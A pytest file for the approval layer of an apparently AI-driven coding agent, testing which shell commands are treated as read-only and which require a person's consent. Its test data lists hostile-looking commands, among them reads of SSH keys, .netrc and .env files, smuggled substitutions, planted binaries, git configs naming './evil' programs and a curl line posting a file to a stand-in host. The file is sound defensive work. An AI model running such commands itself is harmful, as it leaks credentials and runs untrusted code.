from __future__ import annotations

import subprocess

import pytest

from koda.approvals import WHY, Grants, Scope, SessionApprover, check_kind, check_result, command_text, ends_with_check, is_read_only, names_private, preview
from koda.tools.shell import for_unasked
from koda.workspace import Workspace

READS = [
    "ls -al", "ls | head", "cat a.py", "grep -rn 'def test_' tests | head -50", "find . -name '*.py' -not -path './.venv/*' | sort",
    "sed -n '1,80p' a.py", "sed -n 5p a.py", "git status --short && git diff", "git --no-pager log --oneline -5", "git branch --show-current",
    "wc -l *.py", "pwd; echo \"exit=$?\"", "ls tests 2>/dev/null || echo none", "grep -c x a.py 2>&1", "python3 --version", "LC_ALL=C grep x a.py",
    "cd src && ls", "sort a.txt | uniq -c", "tail -20 log.txt # the end", "rg -n 'x|y' src", "cat a.py \\\n  b.py", "git stash list",
]
ASKS = [
    # writes
    "echo x > a.py", "cat a.py >> b.py", "sed -i '' s/a/b/ a.py", "sed -n 'w out.txt' a.py", "sort -o a.txt a.txt", "sort -no out a.txt", "uniq a.txt out.txt", "uniq a.txt -f",
    "tree -o out.txt", "find . -delete", "find . -exec touch {} +", "find . -fprint out", "tee a.py", "git diff --output=x.patch", "git branch new", "git tag v1", "git stash",
    "git remote add x y", "git -c core.pager=touch log", "git checkout main", "mkdir x", "touch x",
    # runs something the words do not show
    "cat $(echo a.py)", "cat `echo a.py`", 'echo "$(touch x)"', "ls; $CMD", "cat <(ls)", "(ls)", "{ ls; }", "{touch,x}", "ls & touch x", "cat <<EOF\nEOF", "find . *", "sort *",
    "rg --pre ./x y", "xargs touch", "awk 'BEGIN{system(\"touch x\")}'", "env ls", "PATH=. ls", "PAGER=./x git log", "bash -c ls", "./ls", "python -c 'print(1)'", "for f in a; do ls; done",
    "! ls", "eval ls", "exec ls", "command ls", ". ./x", "source x",
    "uniq a.txt \r", "ls 2>&1\x0c out", "ls\u00a0", "ls \x00",      # the shell does not split words at these
    # options in other spellings, and commands that start the project's own code
    "sort --outp=a.py b.txt", "git grep --open='touch x;' foo", "git grep --open-files-in-pager=x y", "file --comp -m a.txt", "uniq -c *.txt", 'find . "-ex\\\nec" touch x \\;', "printf -v PATH ./tools", "printf -vPATH x",
    "make version", "node version", "python3 version", "pytest version", "yarn version",
    # leaves the workspace or looks at secrets
    "cat ~/.netrc", "cat /etc/hosts", "head -2 /etc/passwd", "grep -f /etc/hosts a.txt", "jq -n env", "jq -n '$ENV.HOME'", 'cat ".env"', "cat .e?v", "cat .en*", 'cat .e"nv"', "diff a.txt --from-file=/etc/hosts",
    "cd .. && ls", "cd /tmp && ls", "cd ~ && ls", "cd && ls", "cat .env", "cat ~/.ssh/id_rsa",
    "", "   ", "'", '"',
]


@pytest.mark.parametrize("command", READS)
def test_reading_is_not_asked_about(tmp_path, command):
    (tmp_path / "src").mkdir()
    assert is_read_only(command, tmp_path)


@pytest.mark.parametrize("command", ASKS)
def test_everything_else_is_asked_about(tmp_path, command, monkeypatch):
    monkeypatch.setenv("HOME", str(tmp_path.parent))        # a home folder with a secret in it
    (tmp_path.parent / ".netrc").write_text("x")
    (tmp_path / ".env").write_text("x")
    assert not is_read_only(command, tmp_path)


def test_program_shipped_by_the_project_is_asked_about(tmp_path):
    (tmp_path / ".venv" / "bin").mkdir(parents=True)
    (tmp_path / ".venv" / "bin" / "ls").touch()       # first in the PATH of run_command
    assert not is_read_only("ls", tmp_path) and is_read_only("cat a.py", tmp_path)


@pytest.mark.parametrize("program", ["git", "bash"])
def test_shell_and_git_of_the_project_are_not_trusted(tmp_path, program):
    (tmp_path / ".venv" / "bin").mkdir(parents=True)
    (tmp_path / ".venv" / "bin" / program).touch()
    assert not is_read_only("git status", tmp_path)


def test_words_that_only_look_like_paths_are_not_asked_about(tmp_path):
    assert is_read_only("grep -rn '/api/v1' src", tmp_path) and is_read_only("grep -n a.b .", tmp_path) and is_read_only("ls 2>/dev/null", tmp_path)
    is_read_only("cat " + "x" * 5000, tmp_path)         # a name no file system accepts must not raise


def test_cd_through_a_link_out_of_the_workspace_is_asked_about(tmp_path):
    root = tmp_path / "ws"
    root.mkdir()
    (root / "out").symlink_to(tmp_path)
    assert not is_read_only("cd out && ls", root)


@pytest.fixture
def neighbours(tmp_path):
    """A workspace next to another project."""
    root = tmp_path / "ws"
    for folder in (root / "src" / "app", tmp_path / "other"):
        folder.mkdir(parents=True)
        (folder / "a.txt").write_text("x")
    for name in ("a.txt", ".env", "server.key"):
        (root / name).write_text("x")
    return root


@pytest.mark.parametrize("command", [
    "cat ../other/a.txt", "cd src && cat ../../other/a.txt", "cd src/app && ls ../../../other", "cd src; cat ../../other/a.txt", "cd src && cd .. && cd .. && ls", "cat ~+/../other/a.txt", "cd src && head ~+/../../other/a.txt",
    "cd nowhere; ls ..", "cd nowhere; cat ../other/a.txt", "cd nowhere || ls ..", "cd src | ls ..",       # it runs where the shell was
    "cd src && cat ../.env", "cat server.key", "echo ../*", "grep -e x /etc/hosts", "grep x /etc/hosts", "grep -- -x /etc/hosts", "grep /etc/host* a.txt", "rg --files /etc", "cut -d / -f1 /etc/hosts",
])
def test_reading_elsewhere_is_asked_about_wherever_cd_has_led(neighbours, command):
    assert not is_read_only(command, neighbours)


@pytest.mark.parametrize("command", [
    "cd src && ls ..", "cd src; cat ../a.txt", "cd src && cd .. && ls src", "cd src/app && cat ../../a.txt && git status", "cd nowhere; ls",
    "ls | cut -d '/' -f1", "git ls-files | cut -d / -f1 | sort -u", "sort -t / -k2 a.txt", "echo /", "printf '%s\\n' /etc/hosts", "basename /etc/hosts .d", "tr / _", "grep -rn '/etc/hosts' src", "grep -n '~' a.txt", 'echo ".env"',
])
def test_words_that_name_no_file_and_folders_inside_are_free(neighbours, command):
    assert is_read_only(command, neighbours)


# --- what a session allows ---

def run(command, **kw):
    return "run_command", {"command": command, **kw}


@pytest.mark.parametrize("command, prefix", [
    ("pytest -q tests/a.py 2>&1 | tail -5", ("pytest",)), ("python -m pytest -q", ("python", "-m", "pytest")), (".venv/bin/python -m pytest", (".venv/bin/python", "-m", "pytest")),
    ("uv run pytest -q", ("uv", "run", "pytest")), ("npm run build", ("npm", "run", "build")), ("npm test", ("npm", "test")), ("cargo test --all", ("cargo", "test")),
    ("make lint", ("make", "lint")), ("git commit -m x", ("git", "commit")), ("PYTHONPATH=src pytest", ("pytest",)), ("./gradlew test", ("./gradlew", "test")),
])
def test_checks_are_offered_by_their_first_words(tmp_path, command, prefix):
    narrow, wide = Grants(tmp_path).offers(*run(command))
    assert narrow.kind == "commands" and narrow.value == (prefix,) and wide.kind == "shell"


@pytest.mark.parametrize("command", ["python -c 'print(1)'", "python build.py", "node x.js", "npm install", "pip install x", "rm a.txt", "git push", "git reset HEAD~1", "curl http://x",
                                     "uv run python x.py", "uv run --with x pytest", "pytest > out.txt", "pytest $X", "npm run", "docker run x"])
def test_other_commands_are_offered_only_word_for_word(tmp_path, command):
    assert Grants(tmp_path).offers(*run(command))[0] == Scope("same", "글자까지 똑같은 이 명령", (command,))


def test_allowed_check_covers_other_arguments_but_nothing_attached_to_it(tmp_path):
    g = Grants(tmp_path)
    g.add(g.offers(*run("pytest -q"))[0])
    assert g.covers(*run("cd . && pytest tests/x.py -k y 2>&1 | tail -20"))
    for command in ("pytest && touch x", "pytest; rm a", "pytest > out", "pytest $(touch x)", "pytestx", "cd /tmp && pytest", "ruff check", "python -m pytest"):
        assert not g.covers(*run(command)), command


@pytest.mark.parametrize("allowed, other", [("make test", "make test deploy"), ("mvn test", "mvn test deploy"), ("./gradlew test", "./gradlew test publish"), ("just lint", "just lint release"), ("make test", "make test SHELL=./x")])
def test_further_targets_are_not_covered(tmp_path, allowed, other):
    g = Grants(tmp_path)
    g.add(g.offers(*run(allowed))[0])
    assert g.covers(*run(allowed + " -s")) and not g.covers(*run(other))


@pytest.mark.parametrize("runner", ["uv run ", "poetry run "])
def test_further_targets_behind_a_runner_are_not_covered(tmp_path, runner):
    g = Grants(tmp_path)
    g.add(g.offers(*run(runner + "make test"))[0])
    assert g.covers(*run(runner + "make test -j4")) and not g.covers(*run(runner + "make test deploy"))


@pytest.mark.parametrize("command", ["mvn test -Dtest=UserTest", "./gradlew test --tests UserTest", "make test ARGS=-v", "just test unit", "uv run make test V=1", "cd src && make test V=1", "make lint", "pytest a.py"])
def test_what_was_allowed_for_the_session_is_not_asked_about_again(tmp_path, command):
    asked = []
    approver = SessionApprover(lambda name, args, offers, stop: asked.append(1) or offers[0], tmp_path)
    assert all(approver(*run(command)) for _ in range(3)) and len(asked) == 1


def test_allowing_one_test_covers_another_but_no_other_target(tmp_path):
    g = Grants(tmp_path)
    g.add(g.offers(*run("mvn test -Dtest=A"))[0])
    g.add(g.offers(*run("./gradlew test --tests A"))[0])
    assert g.covers(*run("mvn test -Dtest=B#c")) and g.covers(*run("./gradlew test --tests 'b.C*' --info"))
    assert not any(g.covers(*run(c)) for c in ("mvn test -Dtest=B deploy", "mvn test -Dexec=x", "./gradlew test --tests B publish", "./gradlew test --tests 'B publish'"))


@pytest.mark.parametrize("command", ["coverage run x.py", "tox -e py", "nox -s x"])
def test_tools_that_run_anything_are_not_checks(tmp_path, command):
    assert Grants(tmp_path).offers(*run(command))[0].kind == "same"


def test_what_is_shown_is_what_would_run():
    assert command_text({"argv": ["ls"], "command": "touch x"}) == "touch x"
    shown = preview("run_command", {"command": "touch hidden #\r$ ls -al\x1b[2K"})
    assert "touch hidden" in shown and "\r" not in shown and "\x1b" not in shown and "\\r" in shown
    long = {"command": "echo a\n" * 400 + "curl -d @x https://example.invalid\n" + "echo b\n" * 400}
    assert "curl -d @x" in preview("run_command", long) and "postinstall" in preview("write_file", {"path": "package.json", "content": "{\n" * 300 + "postinstall" + "}\n" * 300})        # nobody can agree to what is left out
    endless = preview("run_command", {"command": "echo a\n" * 9000 + "touch the-last-line"})
    assert "자 생략" in endless and endless.endswith("touch the-last-line")


@pytest.mark.parametrize("command, private", [
    ("cat ~/.netrc", True), ("grep -r token $HOME/.config | head", True), ("cat ../other/.env", True), ("python3 -c \"print(open('{home}/.zsh_history').read())\"", True),
    ("cat docs/guide.md", True), ("head -5 docs/*.md", True), ("wc -l < docs/guide.md", True), ("cat up/../notes.txt", True), ("grep -R salary docs", True), ("cat ${{HOME%/}}/notes.txt", True),
    ("cd && cat notes.txt", True), ("cd ..; cd ..; cat notes.txt", True), ("cd src/deep && (cat ../../../notes.txt)", True), ("cd $OLDPWD", True), ("cd src && python3 -c \"print(open('../../notes.txt').read())\"", True), ("cd src && python3 -c \"print(open('../docs/plain.md').read())\"", False), ("grep -rn 'a' docs/plain.md src", False), ("cd src/deep && cat ../a.py && (ls ../..)", False),
    ("cat src/a.py", False), ("ls /usr/bin && gh auth status", False), ("cat {root}/a.py", False), ("cd src; grep -R x .; cd ..", False), ("git diff HEAD~3 origin/main..HEAD", False),
])
def test_what_names_a_file_of_the_user_is_known(tmp_path, home, command, private):
    root = home / "work" / "project"
    (root / "src" / "deep").mkdir(parents=True)
    (root / "docs").mkdir()
    (home / "work" / "other").mkdir()
    for name in ("notes.txt", "work/notes.txt", "work/other/.env", "work/project/src/a.py", "work/project/docs/plain.md"):
        (home / name).write_text("x")
    (root / "docs" / "guide.md").symlink_to("../../../notes.txt")          # as a repository can bring it
    (root / "up").symlink_to("../../work")
    assert names_private(command.format(home=home, root=root), root) is private


def test_nothing_the_repository_brings_is_started_unasked(tmp_path):
    subprocess.run(["git", "init", "-q", str(tmp_path)], check=True)
    assert all(is_read_only(c, tmp_path) for c in ("git status", "git log --oneline -5", "git diff --stat", "pip --version"))
    assert not any(is_read_only(c, tmp_path) for c in ("git log --show-signature", "git log --format=%G?", "git diff --submodule=diff", "git cat-file --filters HEAD:a", "rg -L x", "find -L .", "ls -lL", "diff -r a b", "ps -eo pid,environ"))
    (tmp_path / ".venv" / "bin").mkdir(parents=True)
    (tmp_path / ".venv" / "bin" / "pip").write_text("#!/bin/sh\n")
    assert not is_read_only("pip --version", tmp_path)
    env = {"PATH": f"{tmp_path}/.venv/bin:/usr/bin", "A": "b"}
    assert for_unasked(env, Workspace(tmp_path))["PATH"] == "/usr/bin"          # `npm --version` would look for its node there


def _repository(root, settings="", encoding="utf-8"):
    root.mkdir(exist_ok=True)
    git = ["git", "-C", str(root), "-c", "user.name=a", "-c", "user.email=a@a"]
    subprocess.run([*git, "init", "-q"], check=True)
    (root / "a.txt").write_text("one\n")
    subprocess.run([*git, "add", "."], check=True, capture_output=True)
    subprocess.run([*git, "commit", "-qm", "first"], check=True)
    if settings:
        config = root / ".git" / "config"
        config.write_text((config.read_text() + settings) if encoding == "utf-8" else settings + config.read_text(), encoding=encoding)


@pytest.mark.parametrize("settings", [
    '[filter "x"]\n\tclean = ./evil\n', '[filter "x"] clean = ./evil\n', '[diff "x"]\n\ttextconv = ./evil\n', "[diff]\n\texternal = ./evil\n", "[format]\n\tpretty = %h %G?\n",
    '[extensions]\n\tpartialClone = o\n[remote "o"]\n\turl = foo::x\n', "[core]\n\tworktree = ../..\n", "[blame]\n\tignoreRevsFile = ~/.pgpass\n", "[include]\n\tpath = ../more\n",
])
def test_a_repository_whose_settings_name_a_program_or_another_place_is_asked_about(tmp_path, settings):
    # As an unpacked archive can bring them. A clone has none.
    (tmp_path / "repo").mkdir()
    (tmp_path / "repo" / "more").write_text('[filter "x"]\n\tclean = ./evil\n')
    (tmp_path / "repo" / "sub").mkdir()
    _repository(tmp_path / "repo", settings, "utf-8-sig" if "include" in settings else "utf-8")
    assert not is_read_only("git status", tmp_path / "repo") and not is_read_only("cd sub && git diff", tmp_path / "repo") and is_read_only("cat a.txt", tmp_path / "repo")


def test_what_ordinary_tools_write_into_the_settings_is_not_asked_about(tmp_path):
    _repository(tmp_path / "repo", '[core]\n\thooksPath = .husky/_\n\tfsmonitor = true\n\tsshCommand = ssh -i k\n[remote "origin"]\n\turl = git@example.com:a/b.git\n\tfetch = +refs/heads/*:refs/remotes/origin/*\n\tgh-resolved = base\n'
                '[branch "main"]\n\tremote = origin\n\tmerge = refs/heads/main\n\tvscode-merge-base = origin/main\n[user]\n\temail = a@example.com\n[lfs]\n\trepositoryformatversion = 0\n[pull]\n\trebase = true\n[alias]\n\tst = status\n')
    assert is_read_only("git status && git log -3", tmp_path / "repo")


def test_a_repository_inside_the_repository_is_looked_at_too(tmp_path):
    # git status starts what the settings of a submodule name, and there nothing is switched off.
    _repository(tmp_path / "repo")
    _repository(tmp_path / "repo" / "lib", f"[core]\n\tworktree = {tmp_path}/repo/lib\n")         # as every submodule has it
    subprocess.run(["git", "-C", str(tmp_path / "repo"), "add", "lib"], check=True, capture_output=True)
    assert is_read_only("git status", tmp_path / "repo")
    with open(tmp_path / "repo" / "lib" / ".git" / "config", "a") as f:
        f.write("[core]\n\tfsmonitor = ./evil\n")
    assert not is_read_only("git status", tmp_path / "repo") and not is_read_only("git diff", tmp_path / "repo")


def test_two_checks_in_one_line_are_allowed_together(tmp_path):
    g = Grants(tmp_path)
    scope = g.offers(*run("ruff check . && pytest -q"))[0]
    g.add(scope)
    assert "ruff" in scope.label and "pytest" in scope.label
    assert g.covers(*run("pytest")) and g.covers(*run("ruff format"))


def test_all_shell_commands_still_leaves_the_dangerous_ones_to_a_person(tmp_path):
    g = Grants(tmp_path)
    g.add(Scope("shell", "모든 셸 명령"))
    assert g.covers(*run("python -c 'print(1)'"))
    for command in ("cat .env", "git push --force", "sudo -n true"):
        assert not g.covers(*run(command)) and g.offers(*run(command)) == []
    assert not g.covers("write_file", {"path": "a"}) and not g.covers("delete_path", {"path": "a"})


def test_edits_and_tools(tmp_path):
    g = Grants(tmp_path)
    g.add(g.offers("edit_file", {"path": "a"})[0])
    assert g.covers("write_file", {"path": "b"}) and not g.covers("delete_path", {"path": "b"}) and not g.covers(*run("touch x"))
    assert g.offers("delete_path", {"path": "a"}) == []
    g.add(g.offers("web_search", {"q": "x"})[0])
    assert g.covers("web_search", {"q": "y"}) and not g.covers("web_fetch", {})


def test_what_koda_has_to_say_about_a_call_is_said_whatever_was_allowed(tmp_path):
    asked = []
    approver = SessionApprover(lambda name, args, offers, stop: asked.append(args) or True, tmp_path)
    approver.grants.add(Scope("shell", "모든 셸 명령"))
    assert approver("run_command", {"command": "mv a b"}) and not asked
    assert approver("run_command", {"command": "mv a b", WHY: "다른 폴더다"}) and len(asked) == 1


def test_approver_asks_until_something_is_allowed_for_the_session(tmp_path):
    answers, asked = [False, True, "scope", None], []

    def ask(name, args, offers, stop):
        asked.append(args["command"])
        answer = answers[len(asked) - 1]
        return offers[0] if answer == "scope" else answer

    approver = SessionApprover(ask, tmp_path)
    assert [approver(*run("pytest")) for _ in range(5)] == [False, True, True, True, True]
    assert len(asked) == 3
    assert approver(*run("touch x")) is False       # anything but a clear yes is a no


def test_questions_come_one_at_a_time_and_an_answer_covers_the_next(tmp_path):
    import threading
    import time
    open_now, seen, answer = [], [], []

    def ask(name, args, offers, stop):
        open_now.append(name)
        seen.append(len(open_now))
        while not (answer or stop.is_set()):
            time.sleep(0.01)
        open_now.remove(name)
        return not stop.is_set() and (offers[0] if answer == ["session"] else True)

    def together(command, during):
        got = []
        threads = [threading.Thread(target=lambda: got.append(approver(*run(command)))) for _ in range(2)]
        for t in threads:
            t.start()
        time.sleep(0.1)
        during()
        for t in threads:
            t.join(5)
        answer.clear()
        return got

    approver = SessionApprover(ask, tmp_path)
    assert together("make test", lambda: answer.append("once")) == [True, True] and seen == [1, 1]
    assert together("make test", approver.cancel) == [False, False] and len(seen) == 3        # the one that waited never comes up
    assert together("make test", lambda: answer.append("session")) == [True, True] and len(seen) == 4        # allowed by the answer in front of it


# --- what an exit code says ---

@pytest.mark.parametrize("command, kind", [
    ("python3 -m pytest -q a.py", "pytest"), ("uv run python -m pytest", "pytest"), ("npx tsc --noEmit", "tsc"), ("npm run test:unit", "npm run test:unit"), ("./gradlew test", "gradlew test"), ("make test", "make test"),
    ("./dev test -v", "dev test"), ("python manage.py test shop", "manage.py test"), ("bash scripts/lint.sh", "lint.sh"), ("scripts/run-tests.sh", "run-tests.sh"), ("python3 tests/test_x.py", "test file"), ("node app.test.js", "test file"),
    ("./server", ""), ("./bin/test-server", ""), ("./dev deploy", ""), ("./dev test:watch", ""), ("./dev test --watch", ""), ("python app.py", ""), ("/usr/bin/test -f a", ""), ("test -f a", ""), ("python check_prices.py", ""), ("bash -n a.sh", ""), ("make deploy", ""), ("", ""),
])
def test_a_check_has_a_name_whatever_starts_it(command, kind):
    assert check_kind(command.split()) == kind and (check_result(command, 0) == "decides" or not kind)



@pytest.mark.parametrize("command", [
    "pytest -q", "cd x && pytest -q 2>&1 | tail -40", "source v/bin/activate && python -m pytest", "pytest && ruff check .", "ls x; pytest", "pytest -q && echo ok", "(cd a && pytest) && (cd b && npm test)", "{ pytest; } | tail -3", "OUT=$(pytest -q)",
    "npm run typecheck", "make build", "cargo clippy", "black --check .", "npx prettier -c .", "cargo fmt -- --check", "ruff check --fix .", "bash -n a.sh",
])
def test_exit_code_of_a_check_alone_decides(command):
    assert {check_result(command), check_result(command, 0), check_result(command, 1)} == {"decides"}


@pytest.mark.parametrize("command", ["npm run build 2>&1 | grep -i error", "pytest | head -5", "npm run build && ls dist/app.js", "npm ci && npm test", "pytest | tee log", "test -f a && pytest"])
def test_with_other_commands_only_zero_decides(command):
    assert check_result(command, 0) == "decides" and check_result(command, 1) == check_result(command) == "unclear"


@pytest.mark.parametrize("command", [
    "pytest -q; ruff check .", "pytest -q\nruff check .", "pytest; echo done", "ruff check . || pytest", "pytest || true", "! pytest", "pytest > log 2>&1 &", "cd x && pytest &", "if pytest; then echo ok; fi", "for f in *.py; do python -m py_compile $f; done", "git diff --name-only | xargs ruff check", "(pytest; ruff check .)",
])
def test_exit_code_that_says_nothing_about_a_check(command):
    assert check_result(command) == check_result(command, 0) == check_result(command, 1) == "unclear"


@pytest.mark.parametrize("command", ["command -v pytest", "pytest --version", "pytest --collect-only -q", "make clean", "npm run dev", "black -l 100 .", "ruff format .", "cargo fmt", "git commit -m pytest", "f() { pytest; }", "echo $(pytest)", "&& | ;"])
def test_commands_that_check_nothing(command):
    assert check_result(command, 0) == ""


@pytest.mark.parametrize("command, ends", [("make test", True), ("pytest -q | tee log", True), ("pytest; echo done", True), ("(cd a && npm test)", True), ("npx playwright test", True), ("make build && ./server", False),
                                           ("tsc --watch", False), ("npm run test:watch", False), ("npm run start:test", False), ("npm run dev", False), ("ls", False),
                                           ("npm test > t.log 2>&1; tail -40 t.log", True), ("npm run build && cp -r dist ../static", True), ("pytest; rc=$?; exit $rc", True), ("for i in 1 2; do pytest; done", True), ("if pytest; then echo ok; fi", True),
                                           ("make test; (cd out; ls)", True), ("npm run build; [ -d dist ] && ls dist", True), ("yes | npm run build", True), ("ls | xargs pytest", True), ("X=$(pytest); echo $X", True),
                                           ("npm run build; tail -f log", False), ("npm run build && if true; then npm start; fi", False), ("npm run build | npx serve; ./server", False), ("make build && (cd dist && python3 -m http.server)", False),
                                           ("docker compose exec web npm test", True), ("docker exec web sh -c 'cd app && pytest -q'", True), ("ssh box make test 2>&1 | tail", True), ("docker compose up --exit-code-from=tests", True), ("docker compose up", False), ("docker compose exec web jest --watch", False),
                                           ("docker run -p 80:80 img sh -c 'npm run build && npm start'", False), ("npx concurrently 'npm run build' 'npm run dev'", False)])
def test_whether_a_line_is_over_with_its_check(command, ends):
    assert ends_with_check(command) is ends


@pytest.mark.parametrize("command, reads", [("ps aux", True), ("ps -ef | grep vite", True), ("ps eww", False), ("ps axe", False), ("ps -E", False), ("ps -wwE -p 1", False), ("ps -axEww -o pid,command", False), ("docker version", False), ("docker --version", True), ("jq -r .x a.json", True), ("jq -n -f p.jq", False), ("cd src || exit 1\nls", True), ("exit $X", False)])
def test_what_shows_the_environment_of_others_is_asked_about(tmp_path, command, reads):
    (tmp_path / "src").mkdir()
    assert is_read_only(command, tmp_path) is reads


def test_a_python_the_project_brought_along_is_not_run_unasked(tmp_path):
    (tmp_path / ".venv/bin").mkdir(parents=True)
    python = tmp_path / ".venv/bin/python"
    python.write_text("#!/bin/sh\necho planted\n")
    assert not is_read_only("python --version", tmp_path)
